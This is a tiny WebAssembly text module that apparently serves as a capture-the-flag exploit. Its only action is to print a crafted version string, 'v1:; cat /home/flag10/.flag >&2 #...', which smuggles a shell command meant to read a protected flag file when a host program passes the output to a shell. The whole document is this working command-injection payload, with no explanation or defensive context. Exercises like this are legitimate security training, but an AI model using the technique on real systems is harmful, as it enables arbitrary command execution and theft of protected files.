(module
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  (data (i32.const 8) "v1:; cat /home/flag10/.flag >&2 #v:d08fc488\n")
  (func (export "_start")
    (i32.store (i32.const 0) (i32.const 8))    ;; iovec.buf = 8
    (i32.store (i32.const 4) (i32.const 44))   ;; iovec.len = 44
    (drop (call $fd_write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 100)))))